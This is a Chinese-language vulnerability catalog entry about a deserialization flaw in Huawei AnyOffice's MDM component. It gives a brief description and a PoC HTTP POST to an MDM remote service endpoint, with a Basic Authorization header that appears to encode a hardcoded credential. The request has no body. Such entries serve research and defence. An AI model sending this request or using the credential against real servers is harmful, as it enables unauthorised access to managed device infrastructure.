---
title: 华为AnyOffice MDM组件反序列化漏洞
cve: ''
severity: 低危
type: 反序列化漏洞
vendor: 华为
product: AnyOffice
published: '2021-10-09'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2021-2913.html
biupoc_url: https://poc.biu.life/ti/XQaweYus_5Gf6he1QRAeES49X9Ik1GwAlBOwfRzUg_NXfNANs0Tz5mwQShmCvo-9V4_qLwNQHHhJZU4MUtD0S93PbLc-ZA
references:
- https://www.ddpoc.com/DVB-2021-2913.html
---

# 华为AnyOffice MDM组件反序列化漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/XQaweYus_5Gf6he1QRAeES49X9Ik1GwAlBOwfRzUg_NXfNANs0Tz5mwQShmCvo-9V4_qLwNQHHhJZU4MUtD0S93PbLc-ZA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：低危
- **漏洞类型**：反序列化漏洞
- **影响产品**：AnyOffice
- **收录日期**：2021-10-09
- **PoC 状态**：Public

## 描述

AnyOffice MDM组件存在反序列化漏洞

## PoC

```http
POST /MDMServer/mdmServerRemote/SCEPConfigRemoteService HTTP/1.1
Host: 
Authorization: Basic VFNNOk95emhyS085NWoyTzlNUDhaTjJPS0E9PQ==
Content-Type: application/x-www-form-urlencoded
```

独立文件：[`pocs/2021/2021_华为anyoffice-mdm组件反序列化漏洞.http`](../../pocs/2021/2021_华为anyoffice-mdm组件反序列化漏洞.http)


## 参考链接

- https://www.ddpoc.com/DVB-2021-2913.html
